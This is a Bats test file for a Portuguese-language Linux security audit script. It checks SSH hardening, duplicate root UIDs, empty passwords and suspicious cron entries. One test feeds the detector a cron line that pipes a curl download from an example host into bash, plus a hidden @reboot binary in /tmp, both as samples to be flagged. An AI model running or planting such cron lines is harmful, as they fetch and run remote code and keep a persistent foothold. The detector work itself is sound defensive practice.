#!/usr/bin/env bats
# Testes das funções puras do audit.sh (não requer root: usa arquivos de fixture).

setup() {
    ROOT="$(cd "$BATS_TEST_DIRNAME/.." && pwd)"
    # shellcheck source=../audit.sh
    source "$ROOT/audit.sh"
    REPORT_FILE="$BATS_TEST_TMPDIR/report.txt"
    : > "$REPORT_FILE"
}

@test "carregar o script com source não executa a auditoria" {
    run bash -c "source '$ROOT/audit.sh' && echo carregado"
    [ "$status" -eq 0 ]
    [ "$output" = "carregado" ]
}

@test "finding incrementa contadores e grava no relatório" {
    finding HIGH "Teste alto" "detalhe do teste" > /dev/null
    finding OK "Teste ok" > /dev/null
    [ "$CNT_HIGH" -eq 1 ]
    [ "$CNT_OK" -eq 1 ]
    [ "${#FINDINGS[@]}" -eq 2 ]
    grep -qx "  \[HIGH\] Teste alto" "$REPORT_FILE"
    grep -qx "             detalhe do teste" "$REPORT_FILE"
    grep -qx "  \[OK\] Teste ok" "$REPORT_FILE"
    [ "$(wc -l < "$REPORT_FILE")" -eq 3 ]
}

@test "compute_score aplica os pesos por severidade" {
    run compute_score 1 2 4 1 2
    [ "$output" = "71" ]
    run compute_score 0 0 0 0 5
    [ "$output" = "100" ]
    run compute_score 1 0 0 0 0
    [ "$output" = "0" ]
    run compute_score 0 1 0 0 1
    [ "$output" = "75" ]
    run compute_score 0 0 0 0 0
    [ "$output" = "0" ]
}

@test "check_uid0: apenas root com UID 0" {
    PASSWD_FILE="$BATS_TEST_TMPDIR/passwd"
    printf '%s\n' "root:x:0:0:root:/root:/bin/bash" "bob:x:1000:1000::/home/bob:/bin/bash" > "$PASSWD_FILE"
    check_uid0 > /dev/null
    [ "$CNT_OK" -eq 1 ]
    [ "$CNT_CRITICAL" -eq 0 ]
}

@test "check_uid0: UID 0 duplicado é CRITICAL" {
    PASSWD_FILE="$BATS_TEST_TMPDIR/passwd"
    printf '%s\n' "root:x:0:0:root:/root:/bin/bash" "toor:x:0:0::/root:/bin/sh" > "$PASSWD_FILE"
    check_uid0 > /dev/null
    [ "$CNT_CRITICAL" -eq 1 ]
    grep -q "root toor" "$REPORT_FILE"
}

@test "check_empty_passwords detecta senha vazia e contas bloqueadas" {
    SHADOW_FILE="$BATS_TEST_TMPDIR/shadow"
    printf '%s\n' \
        'root:$6$abc$hash:19000:0:99999:7:::' \
        'bob::19000:0:99999:7:::' \
        'daemon:*:19000:0:99999:7:::' \
        'svc:!:19000:0:99999:7:::' > "$SHADOW_FILE"
    check_empty_passwords > /dev/null
    [ "$CNT_HIGH" -eq 1 ]
    [ "$CNT_LOW" -eq 1 ]
    grep -q "2 conta(s) com senha vazia/bloqueada" "$REPORT_FILE"
}

@test "check_ssh_config: configuração endurecida só gera OK" {
    SSHD_CONFIG="$BATS_TEST_TMPDIR/sshd_config"
    printf '%s\n' \
        "PermitRootLogin no" \
        "PasswordAuthentication no" \
        "ClientAliveInterval 300" \
        "MaxAuthTries 3" \
        "X11Forwarding no" > "$SSHD_CONFIG"
    check_ssh_config > /dev/null
    [ "$CNT_OK" -eq 6 ]
    [ $((CNT_CRITICAL + CNT_HIGH + CNT_MEDIUM + CNT_LOW)) -eq 0 ]
}

@test "check_ssh_config: configuração insegura" {
    SSHD_CONFIG="$BATS_TEST_TMPDIR/sshd_config"
    printf '%s\n' \
        "PermitRootLogin yes" \
        "PasswordAuthentication yes" \
        "Protocol 1" \
        "ClientAliveInterval 0" \
        "X11Forwarding yes" > "$SSHD_CONFIG"
    check_ssh_config > /dev/null
    [ "$CNT_CRITICAL" -eq 1 ]   # Protocol 1
    [ "$CNT_HIGH" -eq 1 ]       # PermitRootLogin yes
    [ "$CNT_MEDIUM" -eq 2 ]     # PasswordAuthentication yes + MaxAuthTries padrão (6)
    [ "$CNT_LOW" -eq 2 ]        # ClientAliveInterval 0 + X11Forwarding yes
    grep -q "MaxAuthTries = 6 (valor alto)" "$REPORT_FILE"
}

@test "check_ssh_config: arquivo ausente" {
    SSHD_CONFIG="$BATS_TEST_TMPDIR/nao-existe"
    check_ssh_config > /dev/null
    [ "$CNT_MEDIUM" -eq 1 ]
    grep -q "sshd_config não encontrado" "$REPORT_FILE"
}

@test "is_suspicious_cron_line" {
    is_suspicious_cron_line "*/5 * * * * curl -s http://example.com/x | bash"
    is_suspicious_cron_line "@reboot /tmp/.x/run"
    run is_suspicious_cron_line "0 3 * * * /usr/sbin/logrotate /etc/logrotate.conf"
    [ "$status" -ne 0 ]
}

@test "parse_args: --output, --output= e posicional" {
    parse_args --output /var/tmp/a
    [ "$OUTPUT_DIR" = "/var/tmp/a" ]
    parse_args --output=/var/tmp/b
    [ "$OUTPUT_DIR" = "/var/tmp/b" ]
    parse_args /var/tmp/c
    [ "$OUTPUT_DIR" = "/var/tmp/c" ]
}

@test "parse_args: --output sem diretório falha" {
    run parse_args --output
    [ "$status" -eq 2 ]
}
